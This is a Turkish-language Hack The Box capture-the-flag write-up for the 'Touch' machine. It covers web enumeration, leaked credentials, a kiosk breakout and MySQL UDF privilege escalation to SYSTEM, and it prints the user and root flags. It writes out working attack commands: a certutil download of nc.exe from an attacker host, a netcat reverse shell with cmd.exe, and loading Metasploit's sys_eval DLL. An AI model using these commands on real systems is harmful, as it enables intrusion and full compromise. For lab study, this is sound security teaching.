---
title: "Hack The Box — Touch Writeup"
date: "2026-11-30"
tags: ["Windows", "Kiosk Mode Bypass", "RDP", "MySQL UDF", "Privilege Escalation"]
excerpt: "Nexion DeviceHub kiosk panelindeki seri numarası doğrulamasının fuzzing ile atlatılması, RDP ile bağlanılan kiosk uygulamasındaki bir hatayla cmd.exe erişimi elde edilmesi ve MySQL root hesabı üzerinden UDF DLL enjeksiyonuyla SYSTEM yetkisine ulaşılması."
read: "15 dk"
cover: "https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/nmap.png"
---

Touch makinesi, bir "Nexion DeviceHub" kiosk cihazının web paneli üzerinden başlıyor. Panel sadece şifre istiyor, kaynak kodundaki bir ipucu şifrenin cihaz seri numarası olduğunu söylüyor. API endpoint'i fuzzing ile bulunan seri numarasıyla panele giriş yapılıyor, panelden RDP credential'ları ele geçiriliyor. RDP ile bağlanılan kiosk uygulaması bir "sınırlı mod" (kiosk mode) ile çalışıyor; bu uygulama kapatma/yeniden tarama akışındaki bir hata ile `cmd.exe`'ye erişim sağlanıyor. Buradan user flag okunuyor, bir reverse shell alınıyor, dosya sisteminde bulunan bir kaynak kod dosyasından MySQL credential'ları ele geçiriliyor ve MySQL root hesabı üzerinden bir UDF (User Defined Function) DLL'i enjekte edilerek `NT AUTHORITY\SYSTEM` yetkisiyle root flag okunuyor.

## 1. Keşif 

İlk adım her zaman olduğu gibi tam port taraması:

```bash
nmap -sC -sV -p- -min-rate 5000 -T4 10.129.158.248 -oN nmap.txt
```

<img width="769" height="446" alt="nmap" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/nmap.png" />


Klasik Windows portları (135 - RPC, 3389 - RDP) yanında, 8443 portunda özel bir web uygulaması (Nexion DeviceHub) çalışıyor. İlk giriş noktası burası olacak, çünkü RDP'ye zaten geçerli bir credential olmadan bağlanamayız.

---

## 2. Web Uygulaması - Login Sayfası ve İpucu

`http://10.129.158.248:8443/login` adresine gidildiğinde sadece bir şifre alanı olan bir login formu görüyoruz. Kullanıcı adı istemiyor, bu da panelin tek-kullanıcılı bir cihaz yönetim arayüzü olduğunu düşündürüyor.

Sayfanın kaynak kodunu incelediğimde şu HTML parçasını buluyorum:

```html
<a class="login-hint" title="The default password is the device serial number included in your DeviceHub packaging.">Forgot your password?</a>
```

**Neden önemli:** Bu ipucu, şifrenin rastgele değil, cihazın seri numarası olduğunu söylüyor. Yani seri numarasını bulmam gerekiyor. CTF başında verilen `Jenny Crawford / KS7X2M` credential'ı burada işe yaramadı (muhtemelen farklı bir bağlam için - örneğin RDP ön kapı kimlik doğrulaması gibi düşünülmüş bir yanıltma/dekoy olabilir), bu yüzden seri numarasını başka bir yoldan bulmam gerekti.

---

## 3. API Fuzzing ve Seri Numarası Keşfi

Panelin altında gizli endpoint'ler olup olmadığını anlamak için dizin fuzzing yaptım:

```bash
ffuf -u http://10.129.158.248:8443/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt -fw 1
```

<img width="941" height="517" alt="ffuf1" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/ffuf1.png" />

Bu tarama `/api` dizinini ortaya çıkardı. Aynı mantıkla bir seviye daha derine indim:

```bash
ffuf -u http://10.129.158.248:8443/api/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt -fw 1
```

<img width="973" height="502" alt="ffuf2" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/ffuf2.png" />

`/api/status` endpoint'i 200 döndü. İçeriği:

<img width="559" height="226" alt="apistatus" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/apistatus.png" />

Bu endpoint kimlik doğrulama gerektirmeden cihaz bilgilerini (ve kritik olarak seri numarasını) sızdırıyor. Bu klasik bir **information disclosure / broken access control** zafiyeti - hassas bir alan (seri numarası = şifre) yetkisiz erişime açık bırakılmış.

`serial` değeri olan `NX-DH-2024-B7042`'yi login formuna şifre olarak girdim ve panele giriş yapmayı başardım.

---

## 4. Dashboard - RDP Credential Keşfi

<img width="974" height="791" alt="dashboard" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/dashboard.png" />

Panel içine girdikten sonra Dashboard sekmesinde "Show" butonuna bastığımda gizlenmiş bir credential seti ortaya çıktı:

| Alan | Değer |
|------|-------|
| Username | `KioskUser` |
| Password | `K!0sk2026#` |

Nmap taramasında 3389 (RDP) portunun açık olduğunu zaten görmüştüm. Bu credential'lar RDP için kullanılmak üzere tasarlanmış gibi duruyor - panel bilinçli ya da bilinçsiz olarak RDP erişim bilgisini sızdırıyor.

---

## 5. RDP Bağlantısı ve Kiosk Bypass

Bulduğum credential'larla RDP bağlantısı kurdum:

```bash
xfreerdp /v:10.129.158.248 /u:KioskUser /sec:rdp /cert:ignore
```
<img width="1176" height="367" alt="rdp" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/rdp.png" />

Bağlantı kurulduğunda karşıma doğrudan bir **kiosk uygulaması** çıktı (masaüstüne değil, kısıtlı bir uygulamaya düşüyorum). Uygulama bir "staff girişi" ekranı sunuyor, dil seçimi yaptırıyor ve ardından panelden aldığım credential'ları giriş olarak istiyor.

<img width="1276" height="828" alt="staff1" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/staff1.png" />

<img width="1278" height="795" alt="staff2" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/staff2.png" />

<img width="1275" height="832" alt="staff3" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/staff3.png" />

Giriş yaptıktan sonra Dashboard'da işlem loglarının düştüğünü gördüm; uygulama bir pasaport/belge tarama adımına geçiyor (muhtemelen bir donanım tarayıcıyı simüle ediyor).

**Bypass mantığı:** Tarama adımı tam olarak başlarken dashboard üzerinden "poweroff" (tarayıcıyı kapat) komutunu tetikledim. Tarayıcı kapalıyken tekrar tarama başlattığımda, uygulama beklenen donanım yanıtını alamadığı için bir **hata ekranına** düşüyor ve bu hata ekranı bana bir link sunuyor. Bu, klasik bir **error-state / race condition** zafiyeti: uygulama, beklenmedik bir donanım hatasını güvenli şekilde ele almıyor ve kısıtlı kiosk modundan çıkan bir pencere açıyor.

<img width="961" height="792" alt="poweroff" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/poweroff.png" />

<img width="1274" height="773" alt="error" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/error.png" />

<img width="1277" height="799" alt="link" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/link.png" />

Açılan hata linkinin adres çubuğuna şunu yazdım:

```
C://Windows//System32//Cmd.exe
```
<img width="1276" height="325" alt="cmdindi" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/cmdindi.png" />

Uygulama bunu bir dosya indirme isteği gibi işleyip `cmd.exe`'yi indirmeme izin verdi. İndirdiğim `cmd.exe`'yi çalıştırdığımda, kiosk modunun dışında, tam yetkili (KioskUser bağlamında) bir komut istemi elde ettim.

Kiosk tarayıcısı/uygulaması, kullanıcı girdisini (adres çubuğu) yeterince doğrulamadan dosya sistemi yoluna izin veriyor - bu bir **path traversal / arbitrary file access** zafiyeti, ve kiosk modundan kaçışın (kiosk breakout) klasik bir örneği.

---

## 6. User Flag

`cmd.exe` üzerinden masaüstüne giderek user flag'i okudum:

<img width="849" height="281" alt="usertxt" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/usertxt.png" />

---

## 7. Reverse Shell - nc.exe

Elimdeki cmd.exe erişimi kararsız olduğu için (kiosk uygulaması arka planda hâlâ çalışıyor olabilir), kalıcı ve temiz bir shell için `nc.exe`'yi hedefe taşıyıp klasik bir reverse shell kurdum.

**Neden nc.exe:** Hedefte PowerShell reverse shell kullanmak yerine netcat'i tercih ettim çünkü basit, güvenilir ve AMSI/Defender gibi savunmalarla daha az karşılaşma riski taşıyor (bu makinede ek bir AV koruması gözlemlemedim).

**Kali tarafında - dosyayı servis etmek için HTTP sunucusu:**
```bash
python3 -m http.server 8000
```

<img width="1132" height="326" alt="serveraçtık" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/servera%C3%A7t%C4%B1k.png" />


**Hedefte - nc.exe'yi indirip (certutil ile, native bir Windows LOLBin kullanarak) doğrudan reverse shell olarak tetikledim:**
```cmd
certutil -urlcache -split -f http://10.10.14.76:8000/nc.exe C:\Temp\nc.exe
C:\Temp\nc.exe -nv 10.10.14.76 1234 -e cmd.exe
```

**Kali tarafında - listener:**
```bash
rlwrap nc -nvlp 1234
```

Bağlantı geldi ve stabil bir shell elde ettim:

<img width="527" height="345" alt="shellaldık" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/shellald%C4%B1k.png" />


## 8. Post-Exploitation - Kaynak Kod İncelemesi

Sistemde gezinirken kiosk uygulamasının backend kaynak kodunu buldum:

```
C:\Program Files\HTB Airways\Kiosk\packages\backend\src\database\index.ts
```

Dosyanın içeriğini okudum:

```cmd
type index.ts
```

ve şu satırı buldum:

<img width="1030" height="298" alt="database" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/database.png" />

<img width="957" height="579" alt="mysqlvar" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/mysqlvar.png" />


Bu, uygulamanın veritabanı bağlantı bilgilerini (**hardcoded credentials**) içeren klasik bir güvenlik hatası. Kaynak kodun dosya sisteminde düz metin olarak erişilebilir bırakılması, local bir saldırgana veritabanına doğrudan erişim imkânı veriyor.

Bu bilgiyle beraber, nmap taramasında görmediğimiz ama `127.0.0.1:3306` üzerinde (localhost'a bağlı, dışarıya kapalı) bir MySQL servisinin çalıştığını öğrenmiş oldum.

---

## 9. MySQL Veritabanı Keşfi

MySQL client'ı `C:\MySQL\bin` dizininde buldum ve bulduğum credential ile bağlandım:

> **Not:** Komutları çalıştırırken tırnak işaretlerine dikkat edin - bazı terminallerden kopyalarken "akıllı tırnak" (`" "`) karakterleri gelebiliyor, bunlar Windows cmd tarafından düz tırnak (`"`) olarak tanınmıyor ve komutu bozuyor.

```cmd
mysql.exe -u kiosk_app -pK!0sk_R3pl1ca#DB -h 127.0.0.1 -P 3306 -e "SHOW DATABASES;"
```

<img width="776" height="129" alt="mysql1" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/mysql1.png" />


`htb_airways` veritabanı ilgi çekici, tablolarına baktım:

```cmd
mysql.exe -u kiosk_app -pK!0sk_R3pl1ca#DB -h 127.0.0.1 -P 3306 htb_airways -e "SHOW TABLES;"
```

**Çıktı:**
```
Tables_in_htb_airways
_htb_staff
_sync_metadata
boarding_passes
booking_passengers
bookings
checkin_log
document_scans
flights
passengers
seat_assignments
```

`_htb_staff` tablosunun ismi (başına `_` ile) diğerlerinden ayrışıyor, bu genelde "internal/sistem" tablolarına işaret eder. İçeriğine baktım:

```cmd
mysql.exe -u kiosk_app -pK!0sk_R3pl1ca#DB -h 127.0.0.1 -P 3306 htb_airways -e "SELECT employee_id, email, auth_code, role, active FROM _htb_staff;"
```

**Çıktı (kısaltılmış):**
```
employee_id    email                       auth_code           role
HTB-97248      mmitchell@htbairways.htb    4601947A40E4BDCE    Cargo Supervisor
HTB-80469      ekovacs@htbairways.htb      D4E96DB85AECAFC4    First Officer
...
```

Bu tablo çalışanlara ait auth_code'ları içeriyor (muhtemelen ayrı bir challenge/kullanım senaryosu için), ancak privilege escalation zincirime doğrudan katkısı olmadı. `_sync_metadata` tablosuna da baktım, sadece senkronizasyon loglarını içeriyordu, credential yoktu - bu yüzden odağımı sistemdeki diğer dosyalara çevirdim.

---

## 10. Root Şifresinin Bulunması

`kiosk_app` kullanıcısının MySQL'de kısıtlı yetkileri vardı (root veritabanlarına erişemiyordu). Root credential'ı bulmak için sistemde otomatik görevleri (scheduled tasks / zamanlanmış script'leri) aramaya başladım ve şunu buldum:

```cmd
dir "C:\ProgramData\HTB Airways" /s /b
```

**Çıktı:**
```
C:\ProgramData\HTB Airways\db-config.ini
C:\ProgramData\HTB Airways\db-sync-replica.ps1
C:\ProgramData\HTB Airways\refresh-dates.bat
C:\ProgramData\HTB Airways\refresh-dates.sql
```

`.bat` dosyası dikkatimi çekti - muhtemelen zamanlanmış bir görev (scheduled task) tarafından periyodik çalıştırılıyor ve içinde root credential'ını barındırıyor olabilir:

```cmd
type "C:\ProgramData\HTB Airways\refresh-dates.bat"
```

**Çıktı:**
```bat
@echo off
C:\MySQL\bin\mysql.exe -u root -pHTB@irw4ys_DB!2026 < "C:\ProgramData\HTB Airways\refresh-dates.sql" 2>nul
```

Bu, otomatik bakım/senkronizasyon script'lerinde **plaintext credential saklamanın** klasik bir örneği. MySQL root şifresi: `HTB@irw4ys_DB!2026`

---

## 11. Privilege Escalation - MySQL UDF (sys_eval) ile SYSTEM Yetkisi

MySQL'de root yetkisi, eğer `FILE` ve plugin dizinine yazma izni varsa, işletim sistemi komutu çalıştırmaya çevrilebilir. Bunun klasik yöntemi **UDF (User Defined Function) injection**: MySQL'e özel bir DLL yükleyip, bu DLL'in export ettiği bir fonksiyonu (`sys_eval`) SQL sorgusu içinden çağırarak OS komutlarını MySQL servis hesabının (genelde SYSTEM) yetkisiyle çalıştırmak.

**Adım 1 - Plugin dizinini doğrula:**
```cmd
mysql.exe -u root -p"HTB@irw4ys_DB!2026" -e "SHOW VARIABLES LIKE 'plugin_dir';"
```
**Çıktı:**
```
Variable_name    Value
plugin_dir       C:\MySQL\lib\plugin\
```

**Adım 2 - Yazma iznini kontrol et:**
```cmd
icacls "C:\MySQL\lib\plugin" > C:\Users\KioskUser\Downloads\perms.txt
type C:\Users\KioskUser\Downloads\perms.txt
```
**Çıktı:**
```
C:\MySQL\lib\plugin BUILTIN\Administrators:(I)(OI)(CI)(F)
                     NT AUTHORITY\SYSTEM:(I)(OI)(CI)(F)
                     BUILTIN\Users:(I)(OI)(CI)(RX)
                     NT AUTHORITY\Authenticated Users:(I)(M)
```
`Authenticated Users` grubunun `(M)` (Modify) iznine sahip olması, dizine dosya yazabileceğimiz anlamına geliyor - UDF saldırısının ön koşulu bu.

**Adım 3 - Metasploit'in hazır UDF DLL'ini Kali'de hazırlayıp servis etmek:**

Metasploit framework paketiyle gelen, önceden derlenmiş Windows UDF DLL'ini kullandım - sıfırdan derlemeye gerek yok:

```bash
cp /usr/share/metasploit-framework/data/exploits/mysql/lib_mysqludf_sys_64.dll /home/kali/Downloads/
cd /home/kali/Downloads
python3 -m http.server 9090
```

**Adım 4 - Hedefte DLL'i plugin dizinine indir:**
```cmd
certutil -urlcache -split -f http://10.10.14.76:9090/lib_mysqludf_sys_64.dll C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll
```
**Çıktı:**
```
****  Online  ****
CertUtil: -URLCache command completed successfully.
```

**Adım 5 - DLL'i MySQL'e UDF olarak kaydet:**
```cmd
mysql.exe -u root -p"HTB@irw4ys_DB!2026" -e "CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys_64.dll';"
```

**Adım 6 - Komut çalıştırmayı doğrula:**
```cmd
mysql.exe -u root -p"HTB@irw4ys_DB!2026" -e "SELECT sys_eval('whoami');"
```
**Çıktı:**
```
sys_eval('whoami')
nt authority\system
```

🎯 **Kritik an:** MySQL servisi `NT AUTHORITY\SYSTEM` olarak çalışıyor - yani `sys_eval` üzerinden çalıştırdığım her komut en yüksek Windows yetkisiyle icra ediliyor.

> **Küçük bir tuzak:** İlk denemede `type C:\Users\Administrator\Desktop\root.txt` komutu `NULL` döndü. Sebebi, MySQL'in tek tırnaklı string'lerinde backslash (`\`) özel bir escape karakteri olması (`\U`, `\A` gibi diziler MySQL tarafından farklı yorumlanıyor ve path bozuluyor). Çözüm: backslash'leri çift yazmak (`\\`).

---

## 12. Root Flag

```cmd
mysql.exe -u root -p"HTB@irw4ys_DB!2026" -e "SELECT sys_eval('type C:\\Users\\Administrator\\Desktop\\root.txt');"
```

**Çıktı:**
```
sys_eval('type C:\\Users\\Administrator\\Desktop\\root.txt')
37ecb57e8e7aa2efa0a599ea0dc6e90f
```

<img width="1088" height="97" alt="roottxt" src="https://raw.githubusercontent.com/burakcanbalta/burakcanbalta.github.io/main/public/img/roottxt.png" />


**User Flag:** `96c15b11cf2291c3488c7217bea75b37`
**Root Flag:** `37ecb57e8e7aa2efa0a599ea0dc6e90f`
